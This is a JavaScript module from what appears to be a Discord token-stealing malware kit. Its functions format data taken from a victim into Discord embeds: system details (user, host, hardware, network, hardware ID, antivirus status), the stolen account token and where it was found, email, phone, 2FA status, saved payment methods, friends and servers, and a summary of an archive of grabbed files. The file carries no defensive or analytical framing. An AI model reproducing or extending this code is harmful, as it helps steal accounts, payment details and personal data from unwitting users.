import config from "../config.js";
import { sys } from "./sysinfo.js";
import { BADGES } from "./discord.js";
import { human } from "./util.js";

const E = {
  session: "<:session:1576771889932533851>",
  hardware: "<:hardware:1576771872748605611>",
  network: "<:network:1576772497112694875>",
  key: "<:kxkey:1576773815218737213>",
  shield: "<:kxshield:1576772569825280000>",
  account: "<:acc:1576774700540108912>",
  id: "<:id:1576774767380275260>",
  badge: "<:badge:1576772372235686028>",
  nitro: "<:nitro:1576772711693156492>",
  boost: "<:boost:1576772440569151670>",
  billing: "<:kxcard:1576775248987029504>",
  mail: "<:mail:1576774798548402327>",
  phone: "<:phone:1576774781758349433>",
  lock: "<:kxlock:1576772406461071360>",
  token: "<:token:1576772333882970206>",
  bio: "<:bio:1576774747134492863>",
  friends: "<:friends:1576771806017093863>",
  guilds: "<:server:1576771778288812032>",
  archive: "<:archive:1576772022048915576>",
  file: "<:archive:1576772022048915576>",
  size: "<:size:1576771925584380031>",
  content: "<:content:1576771959910309980>",
  download: "<:download:1576772266975563817>"
};

const clip = (s, n = 1000) => {
  const t = String(s ?? "").replace(/```/g, "'''").trim();
  return t.length > n ? t.slice(0, n - 1) + "…" : t || "—";
};

const base = (label) => ({
  author: { name: `${config.prefix} · ${label}`, ...(config.logo ? { icon_url: config.logo } : {}) },
  color: config.color,
  footer: { text: `${config.footer} · v1.0`, ...(config.logo ? { icon_url: config.logo } : {}) },
  timestamp: new Date().toISOString()
});

const field = (name, value, inline = true) => {
  const v = String(value ?? "");
  return { name, value: v.length > 1020 ? v.slice(0, 1019) + "…" : v, inline };
};

const ts = (d) => Math.floor(new Date(d).getTime() / 1000);

function uptime() {
  const s = Math.floor(sys.uptime || 0);
  const d = Math.floor(s / 86400);
  const h = Math.floor((s % 86400) / 3600);
  const m = Math.floor((s % 3600) / 60);
  return [d ? `${d}d` : null, `${h}h`, `${m}m`].filter(Boolean).join(" ");
}

export function systemEmbed() {
  const e = base("New session");
  e.title = `${E.session} ${clip(sys.user, 60)} on ${clip(sys.host, 40)}`;
  e.description =
    `> **System** · ${clip(sys.os, 120)}\n` +
    `> **Uptime** · ${uptime()}\n` +
    `> **Captured** · <t:${Math.floor(Date.now() / 1000)}:R>`;

  e.fields = [
    field(`${E.hardware} Hardware`, "```\n" + clip(sys.hardware, 900) + "\n```", false),
    field(`${E.network} Network`, "```\n" + clip(sys.network, 900) + "\n```", false),
    field(`${E.key} HWID`, "```\n" + clip(sys.hwid, 300) + "\n```", false),
    field(`${E.shield} Security`, clip(sys.security, 500) + `\n**AV** · ${clip(sys.av, 120)}`, false)
  ];
  return e;
}

export function accountEmbed(d) {
  const e = base("Discord account");
  e.title = `${E.account} ${clip(d.username, 60)}`;
  e.url = `https://discord.com/users/${d.id}`;
  if (d.avatar) e.thumbnail = { url: d.avatar };

  const badges = Object.entries(BADGES)
    .filter(([b]) => Number(d.badges) & Number(b))
    .map(([, n]) => n)
    .join(" · ") || "None";

  e.description =
    `> **Token location** · ${clip(d.location, 200)}\n` +
    `> **Created** · ${clip(d.created, 60)}`;

  e.fields = [
    field(`${E.id} Identifier`, `\`${d.id}\``),
    field(`${E.badge} Badges`, badges),
    field(`${E.nitro} Nitro`, d.nitro
      ? `${d.nitro}${d.premiumSince ? ` · since <t:${ts(d.premiumSince)}:D>` : ""}`
      : "None"),
    field(`${E.boost} Boosting`, d.boost
      ? `Lv. ${d.boost}${d.boostSince ? ` · since <t:${ts(d.boostSince)}:D>` : ""}`
      : "None"),
    field(`${E.mail} Email`, d.email ? `\`${clip(d.email, 200)}\`` : "None"),
    field(`${E.phone} Phone`, d.phone ? `\`${clip(d.phone, 40)}\`` : "None"),
    field(`${E.lock} 2FA`, d.mfa ? "Enabled" : "Disabled"),
    field(`${E.billing} Billing · ${d.billing}`, d.payments?.length ? d.payments.join("\n") : "None", false)
  ];

  const icons = [...(d.orbIcons ?? []), ...(d.boostIcons ?? [])];
  if (icons.length) e.fields.push({ name: `${E.badge} Badges`, value: clip(icons.join(" "), 900), inline: false });

  e.fields.push({ name: `${E.token} Token`, value: "```\n" + clip(d.token, 300) + "\n```", inline: false });
  if (d.bio) e.fields.push({ name: `${E.bio} Bio`, value: "```\n" + clip(d.bio, 300) + "\n```", inline: false });

  return e;
}

export function hqEmbeds(d) {
  const list = (arr) => {
    const a = arr ?? [];
    return a.length
      ? a.map((x, i) => `\`${String(i + 1).padStart(2, "0")}\` ${x}`).join("\n")
      : "Nothing to see here";
  };

  return [
    {
      ...base("HQ relations"),
      title: `${E.friends} HQ Friends · ${(d.friends ?? []).length}`,
      description: clip(list(d.friends), 3800)
    },
    {
      ...base("HQ relations"),
      title: `${E.guilds} HQ Guilds · ${(d.guilds ?? []).length}`,
      description: clip(list(d.guilds), 3800)
    }
  ];
}

export function dataEmbed(name, size, summary) {
  const e = base("Archive");
  e.title = `${E.archive} Principal Data`;
  e.description =
    `> **${E.file} File** · \`${clip(name, 120)}\`\n` +
    `> **${E.size} Size** · \`${human(size)}\`\n` +
    `> **${E.content} Content** · ${clip(summary || "empty", 400)}`;
  return e;
}